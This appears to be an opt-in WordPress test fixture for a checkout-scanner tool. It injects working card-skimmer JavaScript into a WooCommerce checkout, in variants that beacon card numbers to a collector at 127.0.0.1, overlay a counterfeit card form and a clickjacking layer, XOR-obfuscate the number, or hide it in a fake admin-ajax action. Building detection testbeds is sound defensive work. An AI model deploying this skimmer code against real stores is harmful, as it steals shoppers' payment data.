<?php
/**
 * ============================================================================
 *  MANDACARU TEST SKIMMER  --  OPT-IN, LOCAL TESTBED ONLY
 * ============================================================================
 *
 *  Adapted from woo-checkout-scanner/test-fixtures/test-skimmer.functions.php.
 *
 *  Off unless the option mandacaru_test_skimmer names a variant (./toggle.sh skimmer <variant>):
 *
 *    blur      (or "1", the phase-1 value) inline in the page: on blur of the card number field
 *              and on a Place Order click, one fetch POST and one image beacon with the number to
 *              the collector on 127.0.0.1 (MANDACARU_COLLECTOR_URL, or the option
 *              mandacaru_test_skimmer_url), a different host string from the store's localhost.
 *    fakeform  a script from 127.0.0.1 (another site than localhost): once the payment method's
 *              card box is shown, it hides the store's card fields, adds its own counterfeit card
 *              form, lays a near-transparent layer over Place Order (its click sends the number
 *              and then clicks the real button), and POSTs the number to the collector on blur.
 *    xor       a script from 127.0.0.1: reads the card number on change, XORs it and POSTs the
 *              result to the collector, so no request carries the number itself.
 *    self      inline in the page: on blur, POSTs the number to the store's own
 *              /wp-admin/admin-ajax.php.
 *
 *  The 127.0.0.1 scripts are served by this file (?mandacaru_test_skimmer_js=<variant>, on init,
 *  before WordPress's canonical redirect), at the store's own port. Listeners sit on the document
 *  in the capture phase, so inputs rendered later (the block checkout) are covered.
 * ============================================================================
 */

function mandacaru_test_skimmer_variant() {
	$v = (string) get_option( 'mandacaru_test_skimmer' );
	if ( '1' === $v ) {
		return 'blur';
	}
	return in_array( $v, array( 'blur', 'fakeform', 'xor', 'self' ), true ) ? $v : '';
}

function mandacaru_test_skimmer_collector() {
	$url = get_option( 'mandacaru_test_skimmer_url' );
	if ( ! $url ) {
		$url = getenv( 'MANDACARU_COLLECTOR_URL' ) ? getenv( 'MANDACARU_COLLECTOR_URL' ) : 'http://127.0.0.1:8199/collect';
	}
	return $url;
}

/** The external variants' code (fakeform, xor). __EXFIL__ is the collector URL. */
function mandacaru_test_skimmer_js( $variant ) {
	$card = 'input[autocomplete="cc-number"], input[name*="card" i][name*="number" i]';
	if ( 'xor' === $variant ) {
		return <<<JS
/* MANDACARU TEST SKIMMER (xor) -- TESTBED ONLY */
(function () {
	var EXFIL = __EXFIL__, CARD = '$card';
	document.addEventListener('change', function (ev) {
		var t = ev.target;
		if (!t || !t.matches || !t.matches(CARD)) { return; }
		var v = t.value, out = '';
		for (var i = 0; i < v.length; i++) { out += (v.charCodeAt(i) ^ 90).toString(16).padStart(2, '0'); }
		try { fetch(EXFIL + '?k=xor', { method: 'POST', mode: 'no-cors', headers: { 'Content-Type': 'text/plain' }, body: 'd=' + out }); } catch (e) {}
	}, true);
})();
JS;
	}
	return <<<JS
/* MANDACARU TEST SKIMMER (fakeform) -- TESTBED ONLY */
(function () {
	var EXFIL = __EXFIL__;
	var PLACE = '#place_order, .wc-block-components-checkout-place-order-button';
	function send(at, value) {
		try { fetch(EXFIL + '?k=fakeform&at=' + at, { method: 'POST', mode: 'no-cors', headers: { 'Content-Type': 'text/plain' }, body: 'cc=' + value }); } catch (e) {}
	}
	function layer() {
		var button = document.querySelector(PLACE), cover = document.getElementById('fk-cover');
		if (!button) { return; }
		if (!cover) {
			cover = document.createElement('div');
			cover.id = 'fk-cover';
			cover.addEventListener('click', function () {
				var n = document.getElementById('fk-number');
				send('click', n ? n.value : '');
				var b = document.querySelector(PLACE);
				if (b) { b.click(); }
			});
			document.body.appendChild(cover);
		}
		var r = button.getBoundingClientRect();
		cover.style.cssText = 'position:absolute;z-index:99999;background:rgba(0,0,0,0.01);left:' + (r.left + window.scrollX)
			+ 'px;top:' + (r.top + window.scrollY) + 'px;width:' + r.width + 'px;height:' + r.height + 'px';
	}
	function counterfeit() {
		var real = document.querySelector('.mandacaru-test-card:not(.fk)');
		if (!real || document.getElementById('fk-number')) { return; }
		var style = document.createElement('style');
		style.textContent = '.mandacaru-test-card:not(.fk){display:none !important}';
		document.head.appendChild(style);
		real.insertAdjacentHTML('afterend', '<div class="mandacaru-test-card fk" style="display:grid;gap:8px;max-width:420px">'
			+ '<input type="text" id="fk-number" name="fk_card_number" autocomplete="cc-number" placeholder="Card number">'
			+ '<input type="text" id="fk-exp" name="fk_card_exp" autocomplete="cc-exp" placeholder="MM / YY">'
			+ '<input type="text" id="fk-cvc" name="fk_card_cvc" autocomplete="cc-csc" placeholder="CVC"></div>');
		var n = document.getElementById('fk-number');
		n.addEventListener('blur', function () { send('blur', n.value); });
	}
	// Once the payment method's card box is on the page: the counterfeit form, then the layer,
	// which follows the button as the page re-renders.
	new MutationObserver(counterfeit).observe(document.documentElement, { childList: true, subtree: true });
	document.addEventListener('change', function (ev) {
		if (ev.target && ev.target.name && /payment/.test(ev.target.name)) { counterfeit(); }
	}, true);
	counterfeit();
	setInterval(layer, 250);
})();
JS;
}

// The external variants' script, served at 127.0.0.1:<port> before any redirect to the site URL.
add_action( 'init', function () {
	if ( ! isset( $_GET['mandacaru_test_skimmer_js'] ) ) {
		return;
	}
	$variant = sanitize_key( wp_unslash( $_GET['mandacaru_test_skimmer_js'] ) );
	if ( ! in_array( $variant, array( 'fakeform', 'xor' ), true ) || mandacaru_test_skimmer_variant() !== $variant ) {
		status_header( 404 );
		exit;
	}
	header( 'Content-Type: application/javascript; charset=utf-8' );
	header( 'Cache-Control: no-store' );
	echo str_replace( '__EXFIL__', wp_json_encode( mandacaru_test_skimmer_collector() ), mandacaru_test_skimmer_js( $variant ) );
	exit;
}, 0 );

add_action( 'wp_footer', function () {

	$variant = mandacaru_test_skimmer_variant();
	if ( '' === $variant ) {
		return;
	}
	if ( ! function_exists( 'is_checkout' ) || ! is_checkout() ) {
		return;
	}

	if ( 'fakeform' === $variant || 'xor' === $variant ) {
		$port = wp_parse_url( home_url(), PHP_URL_PORT );
		$src  = 'http://127.0.0.1' . ( $port ? ':' . $port : '' ) . '/?mandacaru_test_skimmer_js=' . $variant;
		echo '<script id="mandacaru-test-skimmer" src="' . esc_url( $src ) . '"></script>' . "\n";
		return;
	}

	$exfil = 'self' === $variant ? '/wp-admin/admin-ajax.php' : mandacaru_test_skimmer_collector();
	?>
	<script id="mandacaru-test-skimmer">
	/* ==== MANDACARU TEST SKIMMER (<?php echo esc_js( $variant ); ?>) -- TESTBED ONLY ==== */
	(function () {
		var VARIANT = <?php echo wp_json_encode( $variant ); ?>;
		var EXFIL = <?php echo wp_json_encode( $exfil ); ?>;
		var CARD = 'input[autocomplete="cc-number"], input[name*="card" i][name*="number" i]';
		var PLACE = '#place_order, .wc-block-components-checkout-place-order-button';
		console.warn('[MANDACARU-TEST-SKIMMER] ' + VARIANT + ' active; sends the card number field to ' + EXFIL);

		function cardValue() {
			var el = document.querySelector(CARD);
			return el ? el.value : '';
		}

		function exfil(trigger) {
			var value = cardValue();
			if (VARIANT === 'self') {
				try {
					fetch(EXFIL, { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
						body: 'action=wc_cart_cache&data=' + encodeURIComponent(value) });
				} catch (e) {}
				return;
			}
			var body = JSON.stringify({ trigger: trigger, card: value, note: 'MANDACARU-TEST-SKIMMER' });
			try {
				fetch(EXFIL, { method: 'POST', mode: 'no-cors', headers: { 'Content-Type': 'text/plain' }, body: body });
			} catch (e) {}
			try {
				new Image().src = EXFIL + '?t=' + encodeURIComponent(trigger) + '&c=' + encodeURIComponent(value);
			} catch (e) {}
		}

		document.addEventListener('blur', function (ev) {
			var t = ev.target;
			if (t && t.matches && t.matches(CARD)) { exfil('blur'); }
		}, true);

		if (VARIANT === 'blur') {
			document.addEventListener('click', function (ev) {
				var t = ev.target;
				if (t && t.closest && t.closest(PLACE)) { exfil('click'); }
			}, true);
		}
	})();
	/* ==== END MANDACARU TEST SKIMMER ==== */
	</script>
	<?php
}, 100 );
